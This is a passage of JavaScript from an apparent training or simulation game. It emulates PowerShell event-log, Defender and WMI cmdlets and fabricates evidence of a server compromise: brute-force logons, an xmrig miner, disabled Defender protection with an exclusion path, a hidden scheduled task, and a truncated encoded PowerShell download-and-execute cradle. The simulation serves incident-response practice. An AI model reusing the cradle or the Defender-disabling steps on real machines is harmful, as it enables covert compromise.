          if (ev.ev === 'link-down') add(h, s + 1, 'System', 'Microsoft-Windows-MsLbfoProvider', 16945, 'Warning', "Member Nic {" + T.linux.uuid('nic' + ev.iface).toLowerCase() + "} Disconnected.");
          break;
        }
        case 'hw:disk_failure':
          add(h, s, 'System', 'percsas3i', 129, 'Warning', 'Reset to device, \\Device\\RaidPort0, was issued.');
          add(h, s + 2, 'System', 'Server Administrator', 2048, 'Error', 'Device failed: Physical Disk 0:1:' + (ev.slot || 0) + ' Controller 0, Connector 0');
          add(h, s + 3, 'System', 'Server Administrator', 2057, 'Warning', 'Virtual disk degraded: Virtual Disk 0 (Virtual Disk0) Controller 0 (' + vdName(dev) + ')');
          break;
        case 'ok:disk_failure':
          add(h, s, 'System', 'Server Administrator', 2121, 'Information', 'Device returned to normal: Physical Disk 0:1:' + (ev.slot || 0) + ' Controller 0, Connector 0');
          break;
        case 'hw:array_failure':
          add(h, s, 'System', 'disk', 7, 'Error', 'The device, \\Device\\Harddisk0\\DR0, has a bad block.');
          add(h, s + 1, 'System', 'Ntfs', 55, 'Error', 'A corruption was discovered in the file system structure on volume C:.\r\n\r\nThe exact nature of the corruption is unknown.  The file system structures need to be scanned online.');
          break;
        case 'hw:memory_ce':
          add(h, s, 'System', 'Microsoft-Windows-WHEA-Logger', 47, 'Warning', 'A corrected hardware error has occurred.\r\n\r\nComponent: Memory\r\nError Source: Corrected Machine Check\r\n\r\nThe details view of this entry contains further information.');
          break;
        case 'hw:memory_failure':
          add(h, s, 'System', 'Microsoft-Windows-WHEA-Logger', 18, 'Error', 'A fatal hardware error has occurred.\r\n\r\nReported by component: Processor Core\r\nError Source: Machine Check Exception\r\nError Type: Cache Hierarchy Error\r\nProcessor APIC ID: 0');
          add(h + 1, 30, 'System', 'Microsoft-Windows-Kernel-Power', 41, 'Critical', 'The system has rebooted without cleanly shutting down first. This error could be caused if the system stopped responding, crashed, or lost power unexpectedly.');
          break;
        case 'hw:vm_crash':
          add(h, s, 'Microsoft-Windows-Hyper-V-Worker-Admin', 'Microsoft-Windows-Hyper-V-Worker', 18590, 'Critical', "'" + vmName(ev.info) + "' has encountered a fatal error. The guest operating system reported that it failed with the following error codes: ErrorCode0: 0x1E, ErrorCode1: 0xFFFFFFFFC0000005. (Virtual machine ID " + T.linux.uuid('vm' + ev.info).toUpperCase() + ')');
          add(h, s + 1, 'Microsoft-Windows-Hyper-V-Worker-Admin', 'Microsoft-Windows-Hyper-V-Worker', 18560, 'Critical', "'" + vmName(ev.info) + "' was turned off as it encountered an error.");
          break;
        case 'ok:vm_crash':
          add(h, s, 'Microsoft-Windows-Hyper-V-Worker-Admin', 'Microsoft-Windows-Hyper-V-Worker', 18500, 'Information', "'" + vmName(ev.info) + "' started successfully. (Virtual machine ID " + T.linux.uuid('vm' + ev.info).toUpperCase() + ')');
          break;
        case 'hw:disk_full':
          add(h, s, 'System', 'srv', 2013, 'Warning', 'The C: disk is at or near capacity.  You may need to delete some files.');
          for (const c of vms().ofHost(state, dev.id)) add(h, s + 2, 'Microsoft-Windows-Hyper-V-Worker-Admin', 'Microsoft-Windows-Hyper-V-Worker', 16050, 'Error', "'" + vms().name(state, c) + "' has been paused because it has run out of disk space on '" + 'C:\\ProgramData\\Microsoft\\Windows\\Virtual Hard Disks\\' + "'. (Virtual machine ID " + W.vmGuid(c) + ')');
          break;
        case 'hw:gpu_failure':
          add(h, s, 'System', 'nvlddmkm', 13, 'Error', '\\Device\\Video' + (ev.slot || 0) + '\r\nGraphics Exception: GPU has fallen off the bus (Xid 79)');
          break;
        case 'reboot':
          add(h, s, 'System', 'User32', 1074, 'Information', 'The process C:\\Windows\\system32\\shutdown.exe (' + host(dev) + ') has initiated the restart of computer ' + host(dev) + ' on behalf of user DC\\Administrator for the following reason: No title for this reason could be found\r\n Reason Code: 0x800000ff\r\n Shutdown Type: restart\r\n Comment: ');
          add(h, s + 20, 'System', 'EventLog', 6006, 'Information', 'The Event log service was stopped.');
          break;
        case 'power-off':
          add(h + 1, 20, 'System', 'Microsoft-Windows-Kernel-Power', 41, 'Critical', 'The system has rebooted without cleanly shutting down first. This error could be caused if the system stopped responding, crashed, or lost power unexpectedly.');
          add(h + 1, 22, 'System', 'EventLog', 6008, 'Error', 'The previous system shutdown at ' + P.tLong(P.kOf(h, s)) + ' on ' + P.dShort(P.kOf(h, s)) + ' was unexpected.');
          break;
        case 'hw:psu_input':
          add(h, s, 'System', 'Server Administrator', 1354, 'Warning', 'Power supply redundancy is degraded. Redundancy unit: System Board PS Redundancy Chassis location: Main System Chassis');
          break;
        default: break;
      }
    }
    // O log guarda o ataque mesmo depois de o incidente ser resolvido.
    const mn = W.compromise(state, dev) || state.incidents.filter((i) => i.kind === 'host_compromise' && i.targetId === dev.id).pop();
    if (mn) {
      const o = mn.openedAt;
      const atk = '45.' + (hash('atk' + dev.id) % 200 + 20) + '.' + (hash('atk2') % 250) + '.' + (hash('atk3' + dev.id) % 250 + 2);
      for (let i = 0; i < 6; i++) add(o - 2, i * 47, 'Security', 'Microsoft-Windows-Security-Auditing', 4625, 'Audit Failure', 'An account failed to log on.\r\n\r\nAccount For Which Logon Failed:\r\n\tAccount Name:\t\tadministrator\r\n\r\nFailure Information:\r\n\tFailure Reason:\t\tUnknown user name or bad password.\r\n\r\nNetwork Information:\r\n\tSource Network Address:\t' + atk);
      add(o - 1, 3000, 'Security', 'Microsoft-Windows-Security-Auditing', 4624, 'Audit Success', 'An account was successfully logged on.\r\n\r\nLogon Type:\t\t\t8\r\n\r\nNew Logon:\r\n\tAccount Name:\t\tAdministrator\r\n\r\nNetwork Information:\r\n\tSource Network Address:\t' + atk + '\r\n\tSource Port:\t\t51832\r\n\r\nLogon Process:\t\tsshd');
      add(o - 1, 3100, 'Microsoft-Windows-Windows Defender/Operational', 'Microsoft-Windows-Windows Defender', 1116, 'Warning', 'Microsoft Defender Antivirus has detected malware or other potentially unwanted software.\r\n Name: Trojan:Win64/CoinMiner!rfn\r\n Severity: Severe\r\n Path: file:_' + W.MINER_DIR + '\\xmrig.exe\r\n Detection Origin: Local machine\r\n Process Name: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe');
      add(o - 1, 3110, 'Microsoft-Windows-Windows Defender/Operational', 'Microsoft-Windows-Windows Defender', 5007, 'Information', 'Microsoft Defender Antivirus Configuration has changed.\r\n Old value: \r\n New value: HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\' + W.MINER_DIR + ' = 0x0');
      add(o - 1, 3112, 'Microsoft-Windows-Windows Defender/Operational', 'Microsoft-Windows-Windows Defender', 5001, 'Warning', 'Real-time Protection scanning for malware and other potentially unwanted software was disabled.');
      add(o - 1, 3120, 'Security', 'Microsoft-Windows-Security-Auditing', 4698, 'Audit Success', 'A scheduled task was created.\r\n\r\nSubject:\r\n\tAccount Name:\t\tAdministrator\r\n\r\nTask Information:\r\n\tTask Name: \t\t\\' + W.TASK + '\r\n\tTask Content: \t\t<Exec><Command>powershell.exe</Command><Arguments>-NoP -NonI -W Hidden -Enc ...</Arguments></Exec>');
      add(o - 1, 3130, 'System', 'Service Control Manager', 7045, 'Information', 'A service was installed in the system.\r\n\r\nService Name:  WinRing0_1_2_0\r\nService File Name:  ' + W.MINER_DIR + '\\WinRing0x64.sys\r\nService Type:  kernel mode driver\r\nService Start Type:  demand start');
      add(o - 1, 3140, 'Windows PowerShell', 'PowerShell', 400, 'Information', 'Engine state is changed from None to Available.\r\n\r\nDetails:\r\n\tHostApplication=powershell.exe -NoP -NonI -W Hidden -Enc ' + 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA...');
    }
    out.sort((a, b) => b.h - a.h || b.s - a.s);
    return out;
  }
  const LEVELS = { Critical: 1, Error: 2, Warning: 3, Information: 4, 'Audit Success': 0, 'Audit Failure': 0 };
  const CLASSIC = ['System', 'Application', 'Security', 'Windows PowerShell'];
  def('Get-EventLog', 'LogName:0 InstanceId:1 Newest<int> EntryType Source Message After Before Index UserName List! AsString! ComputerName', (c) => {
    if (c.P.List) { for (const n of ['Application', 'HardwareEvents', 'Internet Explorer', 'Key Management Service', 'Security', 'System', 'Windows PowerShell']) c.out(obj('System.Diagnostics.EventLog', { Max_K: n === 'Security' ? 131072 : 20480, Retain: 0, OverflowAction: 'OverwriteAsNeeded', Entries: events(c.env).filter((e) => e.log === n).length, Log: n })); return; }
    if (c.P.LogName == null) return c.err({ msg: 'Cannot process command because of one or more missing mandatory parameters: LogName.', kind: 'InvalidArgument', exc: 'ParameterBindingException', id: 'MissingMandatoryParameter' });
    const log = CLASSIC.find((x) => lower(x) === lower(c.P.LogName));
    if (!log) return c.err({ msg: "The event log '" + fmtValue(c.P.LogName) + "' on computer '.' does not exist.", cat: 'NotSpecified: (:) [Get-EventLog], InvalidOperationException', id: 'System.InvalidOperationException,Microsoft.PowerShell.Commands.GetEventLogCommand' });
    let list = events(c.env).filter((e) => e.log === log);
    if (c.P.EntryType != null) { const ts = toList(c.P.EntryType).map((x) => lower(x)); list = list.filter((e) => ts.includes(lower(e.lvl === 'Critical' ? 'Error' : e.lvl === 'Audit Success' ? 'SuccessAudit' : e.lvl === 'Audit Failure' ? 'FailureAudit' : e.lvl))); }
    if (c.P.Source != null) { const re = wildRe(fmtValue(c.P.Source)); list = list.filter((e) => re.test(e.src)); }
    if (c.P.InstanceId != null) { const ids = toList(c.P.InstanceId).map((x) => toNum(x)); list = list.filter((e) => ids.includes(e.id)); }
    if (c.P.Message != null) { const re = wildRe(fmtValue(c.P.Message)); list = list.filter((e) => re.test(e.msg)); }
    if (c.P.After != null) { const a = P.cast(c.R, 'datetime', c.P.After).valueOf(); list = list.filter((e) => P.mkDate(e.h, e.s).valueOf() > a); }
    if (c.P.Newest != null) list = list.slice(0, toNum(c.P.Newest));
    if (!list.length) return c.err({ msg: 'No matches found', cat: 'ObjectNotFound: (:) [Get-EventLog], ArgumentException', id: 'GetEventLogNoEntriesFound,Microsoft.PowerShell.Commands.GetEventLogCommand' });
    let idx = 20000 + hash('idx' + c.dev.id) % 9000 + list.length;
    for (const e of list) {
      const t = P.mkDate(e.h, e.s);
      c.out(obj('System.Diagnostics.EventLogEntry#' + log + '/' + e.src + '/' + e.id, { Index: idx--, EntryType: e.lvl === 'Critical' ? 'Error' : e.lvl === 'Audit Success' ? 'SuccessAudit' : e.lvl === 'Audit Failure' ? 'FailureAudit' : e.lvl, InstanceId: e.id, Message: e.msg.replace(/\r\n/g, '\n'), Category: '(0)', CategoryNumber: 0, ReplacementStrings: [], Source: e.src, TimeGenerated: t, TimeWritten: t, UserName: e.log === 'Security' ? null : 'NT AUTHORITY\\SYSTEM', EventID: e.id, MachineName: T.hostName(c.dev) + '.dc.local' }, { __grp: 'EventLogEntry', __lvl: e.lvl }));
    }
  }, { syn: 'Log clássico: Get-EventLog -LogName System -Newest 20 -EntryType Error' });
  const MON3 = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
  VIEWS.EventLogEntry = {
    table: [col('Index', 'Index', 'r', 8), col('Time', (o) => { const k = o.TimeGenerated.__k; return MON3[k.M - 1] + ' ' + T.z2(k.D) + ' ' + T.z2(k.hh) + ':' + T.z2(k.mm); }, 'l', 12), col('EntryType', 'EntryType', 'l', 11), col('Source', 'Source', 'l', 20), col('InstanceID', 'InstanceId', 'r', 11), col('Message', (o) => o.Message.split('\n')[0])],
    cls: (o) => (o.__lvl === 'Critical' || o.__lvl === 'Error' || o.__lvl === 'Audit Failure' ? 'err' : o.__lvl === 'Warning' ? 'warn' : null),
  };
  VIEWS['System.Diagnostics.EventLog'] = { table: [col('Max(K)', 'Max_K', 'r', 6), col('Retain', 'Retain', 'r', 6), col('OverflowAction', 'OverflowAction', 'l', 18), col('Entries', 'Entries', 'r', 8), col('Log', 'Log')] };
  const WINLOGS = ['Application', 'System', 'Security', 'Setup', 'Windows PowerShell', 'Microsoft-Windows-Hyper-V-Worker-Admin', 'Microsoft-Windows-Hyper-V-VMMS-Admin', 'Microsoft-Windows-Windows Defender/Operational', 'OpenSSH/Operational', 'Microsoft-Windows-TaskScheduler/Operational'];
  def('Get-WinEvent', 'LogName:0 MaxEvents<long> FilterHashtable ListLog ProviderName FilterXPath Oldest! Force! ComputerName', (c) => {
    if (c.P.ListLog != null) {
      const re = wildRe(fmtValue(c.P.ListLog));
      for (const n of WINLOGS.filter((x) => re.test(x))) c.out(obj('System.Diagnostics.Eventing.Reader.EventLogConfiguration', { LogMode: n === 'Security' ? 'Circular' : 'Circular', MaximumSizeInBytes: n === 'Security' ? 134217728 : 20971520, RecordCount: events(c.env).filter((e) => e.log === n).length, LogName: n }));
      return;
    }
    let list = events(c.env);
    const fh = c.P.FilterHashtable && isObj(c.P.FilterHashtable) ? c.P.FilterHashtable : null;
    const ln = fh ? P.getProp(fh, 'LogName') : c.P.LogName;
    const pn = fh ? P.getProp(fh, 'ProviderName') : c.P.ProviderName;
    if (ln == null && pn == null) return c.err({ msg: 'There is not an event log on the localhost computer that matches "*".', cat: 'ObjectNotFound: (*:String) [Get-WinEvent], Exception', id: 'NoMatchingLogsFound,Microsoft.PowerShell.Commands.GetWinEventCommand' });
    if (ln != null) {
      const names = toList(ln).map(fmtValue);
      const ok = names.map((n) => WINLOGS.find((x) => lower(x) === lower(n)));
      const bad = names.filter((n, i) => !ok[i]);
      if (bad.length) { c.err({ msg: 'There is not an event log on the localhost computer that matches "' + bad[0] + '".', cat: 'ObjectNotFound: (' + bad[0] + ':String) [Get-WinEvent], Exception', id: 'NoMatchingLogsFound,Microsoft.PowerShell.Commands.GetWinEventCommand' }); if (!ok.some(Boolean)) return; }
      list = list.filter((e) => ok.includes(e.log));
    }
    if (pn != null) { const re = toList(pn).map((x) => wildRe(fmtValue(x))); list = list.filter((e) => re.some((r) => r.test(e.src))); }
    if (fh) {
      const id = P.getProp(fh, 'Id'), lvl = P.getProp(fh, 'Level'), st = P.getProp(fh, 'StartTime');
      if (id != null) { const ids = toList(id).map((x) => toNum(x)); list = list.filter((e) => ids.includes(e.id)); }
      if (lvl != null) { const ls = toList(lvl).map((x) => toNum(x)); list = list.filter((e) => ls.includes(LEVELS[e.lvl])); }
      if (st != null) { const a = P.cast(c.R, 'datetime', st).valueOf(); list = list.filter((e) => P.mkDate(e.h, e.s).valueOf() >= a); }
    }
    if (c.P.Oldest) list = list.slice().reverse();
    if (c.P.MaxEvents != null) list = list.slice(0, toNum(c.P.MaxEvents));
    if (!list.length) return c.err({ msg: 'No events were found that match the specified selection criteria.', cat: 'ObjectNotFound: (:) [Get-WinEvent], Exception', id: 'NoMatchingEventsFound,Microsoft.PowerShell.Commands.GetWinEventCommand' });
    let rid = 40000 + hash('rid' + c.dev.id) % 9000 + list.length;
    for (const e of list) c.out(obj('System.Diagnostics.Eventing.Reader.EventLogRecord', { Message: e.msg.replace(/\r\n/g, '\n'), Id: e.id, Version: 0, Qualifiers: null, Level: LEVELS[e.lvl], Task: 0, Opcode: 0, Keywords: e.lvl.startsWith('Audit') ? (e.lvl === 'Audit Success' ? -9214364837600034816 : -9218868437227405312) : -9223372036854775808, RecordId: rid--, ProviderName: e.src, ProviderId: T.linux.uuid('prov' + e.src), LogName: e.log, ProcessId: 4, ThreadId: 100, MachineName: T.hostName(c.dev) + '.dc.local', UserId: null, TimeCreated: P.mkDate(e.h, e.s), LevelDisplayName: e.lvl.startsWith('Audit') ? 'Information' : e.lvl, KeywordsDisplayNames: e.lvl.startsWith('Audit') ? [e.lvl] : [] }, { __grp: 'WinEvent', __lvl: e.lvl }));
  }, { syn: 'Eventos: Get-WinEvent -LogName System -MaxEvents 20' });
  VIEWS.WinEvent = {
    custom(grp) {
      const lines = [];
      let cur = null;
      const cls = (o) => (o.__lvl === 'Critical' || o.__lvl === 'Error' || o.__lvl === 'Audit Failure' ? 'err' : o.__lvl === 'Warning' ? 'warn' : null);
      for (const o of grp) {
        if (o.ProviderName !== cur) {
          if (cur !== null) lines.push('');
          cur = o.ProviderName;
          lines.push('', '   ProviderName: ' + cur, '', 'TimeCreated                     Id LevelDisplayName Message', '-----------                     -- ---------------- -------');
        }
        const k = o.TimeCreated.__k;
        const t = pad(P.dShort(k) + ' ' + P.tLong(k), 26) + lpad(o.Id, 8) + ' ' + pad(o.LevelDisplayName, 16) + ' ' + o.Message.split('\n')[0];
        const cl = cls(o);
        lines.push(cl ? { t: t.length > 120 ? t.slice(0, 117) + '...' : t, c: cl } : t.length > 120 ? t.slice(0, 117) + '...' : t);
      }
      lines.push('');
      return lines;
    },
  };
  VIEWS['System.Diagnostics.Eventing.Reader.EventLogConfiguration'] = { table: [col('LogMode', 'LogMode', 'l', 9), col('MaximumSizeInBytes', 'MaximumSizeInBytes', 'r', 18), col('RecordCount', 'RecordCount', 'r', 11), col('LogName', 'LogName')] };
  def('Clear-EventLog', 'LogName:0 ComputerName', (c) => { c.note('(limpar o log apaga as evidências de incidentes: o NOC exige que os logs sejam preservados)'); }, { syn: 'Limpa um log (bloqueado)' });
  native('wevtutil', (c) => {
    const a = lower(c.argv[0]);
    if (a === 'el' || a === 'enum-logs') { c.outAll(WINLOGS); return; }
    if (a === 'cl' || a === 'clear-log') { c.note('(limpar o log apaga as evidências de incidentes: o NOC exige que os logs sejam preservados)'); return; }
    if (a === 'qe' || a === 'query-events') { const log = c.argv[1] || 'System'; const n = +(c.argv.find((x) => /^\/c:\d+/i.test(x)) || '/c:10').split(':')[1]; for (const e of events(c.env).filter((x) => lower(x.log) === lower(log)).slice(0, n)) c.out('Event[' + e.id + ']: ' + P.fmtDate(P.kOf(e.h, e.s), 's') + ' ' + e.src + ' ' + e.lvl + ' ' + e.msg.split('\r\n')[0]); return; }
    c.outAll(['Windows Events Command Line Utility.', '', 'Enables you to retrieve information about event logs and publishers, install', 'and uninstall event manifests, run queries, and export, archive and clear logs.', '', 'Usage:', '', 'wevtutil COMMAND [ARGUMENT [ARGUMENT] ...] [/OPTION:VALUE [/OPTION:VALUE] ...]', '', 'Common commands:', '', 'el | enum-logs          List log names.', 'qe | query-events       Query events from a log or log file.', 'cl | clear-log          Clear a log.']);
  });

  // =====================================================================
  // Microsoft Defender
  // =====================================================================
  function mp(env) {
    const ws = W.winState(env);
    const mn = W.compromise(env.state, env.dev);
    const rtOff = ws.mp.rt != null ? !ws.mp.rt : !!mn;
    const excl = ws.mp.excl != null ? ws.mp.excl : mn ? [W.MINER_DIR] : [];
    return { rtOff, excl, mn, ws };
  }
  def('Get-MpComputerStatus', 'CimSession', (c) => {
    const m = mp(c.env);
    const sig = P.mkDate(Math.max(0, c.state.time.hour - 7), 1234);
    const o = { AMEngineVersion: '1.1.25090.3', AMProductVersion: '4.18.25090.3000', AMRunningMode: 'Normal', AMServiceEnabled: true, AMServiceVersion: '4.18.25090.3000', AntispywareEnabled: true, AntispywareSignatureAge: 0, AntispywareSignatureLastUpdated: sig, AntispywareSignatureVersion: '1.441.' + (200 + hash('sig' + c.state.time.hour) % 300) + '.0', AntivirusEnabled: true, AntivirusSignatureAge: 0, AntivirusSignatureLastUpdated: sig, AntivirusSignatureVersion: '1.441.' + (200 + hash('sig' + c.state.time.hour) % 300) + '.0', BehaviorMonitorEnabled: !m.rtOff, ComputerID: W.vmGuid({ id: 'mp' + c.dev.id }), ComputerState: m.mn ? 4 : 0, FullScanAge: 4294967295, IoavProtectionEnabled: !m.rtOff, IsTamperProtected: false, IsVirtualMachine: false, LastFullScanSource: 0, NISEnabled: !m.rtOff, NISEngineVersion: '1.1.25090.3', OnAccessProtectionEnabled: !m.rtOff, QuickScanAge: 1, QuickScanEndTime: P.mkDate(Math.max(0, c.state.time.hour - 22), 420), RealTimeProtectionEnabled: !m.rtOff, RealTimeScanDirection: 0, PSComputerName: null };
    c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Defender/MSFT_MpComputerStatus', o, { __bad: m.rtOff }));
    if (m.rtOff && m.mn) c.note('(RealTimeProtectionEnabled False e IsTamperProtected False: alguém desligou o Defender. Veja Get-MpPreference | Select DisableRealtimeMonitoring,ExclusionPath)');
  }, { syn: 'Estado do Microsoft Defender' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Defender/MSFT_MpComputerStatus'] = { list: (o) => Object.keys(o).map((k) => col(k)), cls: null };
  def('Get-MpPreference', 'CimSession', (c) => {
    const m = mp(c.env);
    c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Defender/MSFT_MpPreference', { CheckForSignaturesBeforeRunningScan: false, DisableArchiveScanning: false, DisableBehaviorMonitoring: m.rtOff, DisableIOAVProtection: m.rtOff, DisableRealtimeMonitoring: m.rtOff, DisableScriptScanning: false, ExclusionExtension: null, ExclusionPath: m.excl.length ? m.excl : null, ExclusionProcess: null, MAPSReporting: 2, PUAProtection: 1, ScanAvgCPULoadFactor: 50, ScanScheduleDay: 0, ScanScheduleQuickScanTime: '00:00:00', SignatureUpdateInterval: 8, SubmitSamplesConsent: 1, PSComputerName: null }));
  }, { syn: 'Configuração do Defender (exclusões!)' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Defender/MSFT_MpPreference'] = { list: (o) => Object.keys(o).map((k) => col(k)) };
  /** Com a proteção em tempo real ligada e sem exclusão, o Defender pega o xmrig em execução. */
  function autoDetect(c) {
    const m = mp(c.env);
    if (m.rtOff || !W.minerAlive(c.state, c.dev)) return;
    if (m.excl.some((x) => lower(W.MINER_DIR).startsWith(lower(x).replace(/\\$/, '')))) return;
    m.ws.mp.found = c.state.time.hour;
    SEC().killMiner(c.state, c.dev.id);
    c.note('(o Defender detectou Trojan:Win64/CoinMiner!rfn e pôs o xmrig.exe em quarentena' + (W.taskAlive(c.state, c.dev) ? '; a tarefa agendada vai trazê-lo de volta: apague-a)' : ')'));
  }
  def('Set-MpPreference', 'DisableRealtimeMonitoring<bool> DisableBehaviorMonitoring<bool> DisableIOAVProtection<bool> ExclusionPath ExclusionProcess SignatureUpdateInterval Force!', (c) => {
    const m = mp(c.env);
    if (c.P.DisableRealtimeMonitoring != null) m.ws.mp.rt = !truthy0(c.P.DisableRealtimeMonitoring);
    if (c.P.ExclusionPath != null) m.ws.mp.excl = toList(c.P.ExclusionPath).map(fmtValue);
    autoDetect(c);
  }, { syn: 'Muda a configuração do Defender' });
  const truthy0 = (v) => P.truthy(v);
  def('Add-MpPreference', 'ExclusionPath ExclusionProcess ExclusionExtension Force!', (c) => { const m = mp(c.env); if (c.P.ExclusionPath != null) m.ws.mp.excl = m.excl.concat(toList(c.P.ExclusionPath).map(fmtValue)); }, { syn: 'Acrescenta exclusões' });
  def('Remove-MpPreference', 'ExclusionPath ExclusionProcess ExclusionExtension Force!', (c) => { const m = mp(c.env); if (c.P.ExclusionPath != null) { const rm = toList(c.P.ExclusionPath).map((x) => lower(fmtValue(x))); m.ws.mp.excl = m.excl.filter((x) => !rm.includes(lower(x))); } autoDetect(c); }, { syn: 'Remove exclusões' });
  def('Update-MpSignature', 'UpdateSource', (c) => { if (!(c.env.snap && c.env.snap.net.internetUp)) c.err({ msg: 'Virus and spyware definitions update was completed with errors.', cat: 'NotSpecified: (MSFT_MpSignature:ROOT\\Microsoft\\...\\MSFT_MpSignature) [Update-MpSignature], CimException', id: 'HRESULT 0x80072ee7,Update-MpSignature' }); }, { syn: 'Atualiza as assinaturas' });
  def('Start-MpScan', 'ScanType ScanPath AsJob! CimSession', (c) => {
    const m = mp(c.env);
    const alive = W.minerAlive(c.state, c.dev);
    const path = c.P.ScanPath != null ? fmtValue(c.P.ScanPath) : null;
    const covers = !path || lower(W.MINER_DIR).startsWith(lower(path).replace(/\\$/, ''));
    if (!m.mn || !covers) return;
    if (m.excl.some((x) => lower(W.MINER_DIR).startsWith(lower(x).replace(/\\$/, '')))) return c.note('(a varredura não achou nada porque ' + W.MINER_DIR + ' está nas exclusões do Defender — confira com Get-MpPreference)');
    m.ws.mp.found = c.state.time.hour;
    if (alive) SEC().killMiner(c.state, c.dev.id);
    c.note('(o Defender removeu o xmrig.exe' + (W.taskAlive(c.state, c.dev) ? ', mas a tarefa agendada vai baixá-lo de novo: remova a tarefa)' : ')'));
  }, { syn: 'Varredura do Defender' });
  def('Get-MpThreatDetection', 'ThreatID CimSession', (c) => {
    const m = mp(c.env);
    if (!m.mn) return;
    const t = (h, ok) => c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Defender/MSFT_MpThreatDetection', { ActionSuccess: ok, AdditionalActionsBitMask: 0, AMProductVersion: '4.18.25090.3000', CleaningActionID: ok ? 2 : 0, CurrentThreatExecutionStatusID: ok ? 0 : 1, DetectionID: '{' + T.linux.uuid('det' + h).toUpperCase() + '}', DetectionSourceTypeID: ok ? 2 : 3, DomainUser: ok ? 'NT AUTHORITY\\SYSTEM' : 'DC\\Administrator', InitialDetectionTime: P.mkDate(h, 3100), LastThreatStatusChangeTime: P.mkDate(h, 3105), ProcessName: ok ? 'Unknown' : 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', RemediationTime: ok ? P.mkDate(h, 3106) : null, Resources: ['file:_' + W.MINER_DIR + '\\xmrig.exe'], ThreatID: 2147752387, ThreatStatusErrorCode: ok ? 0 : 2147942405, ThreatStatusID: ok ? 3 : 107, PSComputerName: null }));
    t(m.mn.openedAt - 1, false);
    if (m.ws.mp.found != null) t(m.ws.mp.found, true);
  }, { syn: 'Detecções do Defender' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Defender/MSFT_MpThreatDetection'] = { list: (o) => Object.keys(o).map((k) => col(k)) };
  def('Get-MpThreat', 'ThreatID CimSession', (c) => {
    const m = mp(c.env);
    if (!m.mn) return;
    c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Defender/MSFT_MpThreat', { CategoryID: 6, DidThreatExecute: true, IsActive: !!W.minerAlive(c.state, c.dev), Resources: ['file:_' + W.MINER_DIR + '\\xmrig.exe'], RollupStatus: 33, SchemaVersion: '1.0.0.0', SeverityID: 5, ThreatID: 2147752387, ThreatName: 'Trojan:Win64/CoinMiner!rfn', TypeID: 0, PSComputerName: null }));
  }, { syn: 'Ameaças conhecidas' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Defender/MSFT_MpThreat'] = { list: (o) => Object.keys(o).map((k) => col(k)) };

  // =====================================================================
  // CIM / WMI
  // =====================================================================
  function cimClass(c, cls) {
    const { state, dev } = c.env;
    const sp = DCT.sim.hw.specs(dev);
    const cpu = HW.cpus[dev.config.cpu];
    const amd = /AMD/.test(cpu.name);
    const m = W.memInfo(c.env);
    const ven = EQ[dev.model].vendor === 'Dell' ? 'Dell Inc.' : EQ[dev.model].vendor;
    const u = T.linux.diskUsage(state, dev);
    const mk = (n, o, view) => obj('Microsoft.Management.Infrastructure.CimInstance#root/cimv2/' + n, o, { __grp: 'cim:' + n, __view: view });
    switch (lower(cls)) {
      case 'win32_operatingsystem': return [mk('Win32_OperatingSystem', { SystemDirectory: 'C:\\Windows\\system32', Organization: DCT.sim.company.name(state), BuildNumber: '26100', RegisteredUser: 'Windows User', SerialNumber: '00454-60000-00001-AA' + String(hash('pid' + dev.id) % 1000).padStart(3, '0'), Version: W.BUILD, Caption: W.osName(dev), CSName: host(dev), OSArchitecture: '64-bit', InstallDate: P.mkDate(W.instHour(c.env), 1867), LastBootUpTime: P.mkDate(dev.bootAt || 0, 644), LocalDateTime: c.R.now(), FreePhysicalMemory: m.freeMB * 1024, TotalVisibleMemorySize: m.totalMB * 1024, FreeVirtualMemory: (m.freeMB + 30000) * 1024, TotalVirtualMemorySize: (m.totalMB + 32768) * 1024, NumberOfProcesses: W.procs(c.env).length, NumberOfUsers: 2, OSLanguage: 1033, ProductType: 3, ServicePackMajorVersion: 0, Status: 'OK', WindowsDirectory: 'C:\\Windows' })];
      case 'win32_computersystem': return [mk('Win32_ComputerSystem', { Name: host(dev), PrimaryOwnerName: 'Windows User', Domain: 'dc.local', TotalPhysicalMemory: m.totalMB * MB, Model: EQ[dev.model].name, Manufacturer: ven, DNSHostName: T.hostName(dev), DomainRole: 3, HypervisorPresent: true, NumberOfLogicalProcessors: sp.vcpu, NumberOfProcessors: dev.config.cpuCount, PartOfDomain: true, SystemType: 'x64-based PC', Status: 'OK', UserName: null })];
      case 'win32_processor': return Array.from({ length: dev.config.cpuCount }, (_, i) => mk('Win32_Processor', { DeviceID: 'CPU' + i, Name: cpu.name, Caption: amd ? 'AMD64 Family 25 Model 17 Stepping 1' : 'Intel64 Family 6 Model 143 Stepping 8', MaxClockSpeed: Math.round(cpu.ghz * 1000), SocketDesignation: 'CPU' + (i + 1), Manufacturer: amd ? 'AuthenticAMD' : 'GenuineIntel', NumberOfCores: Math.round(sp.vcpu / dev.config.cpuCount / 2), NumberOfLogicalProcessors: Math.round(sp.vcpu / dev.config.cpuCount), LoadPercentage: Math.round(Math.min(100, 3 + (W.minerAlive(state, dev) ? 92 : 0) + (hash('lp' + state.time.hour + i) % 30))), CurrentClockSpeed: Math.round(cpu.ghz * 1000), Status: 'OK' }));
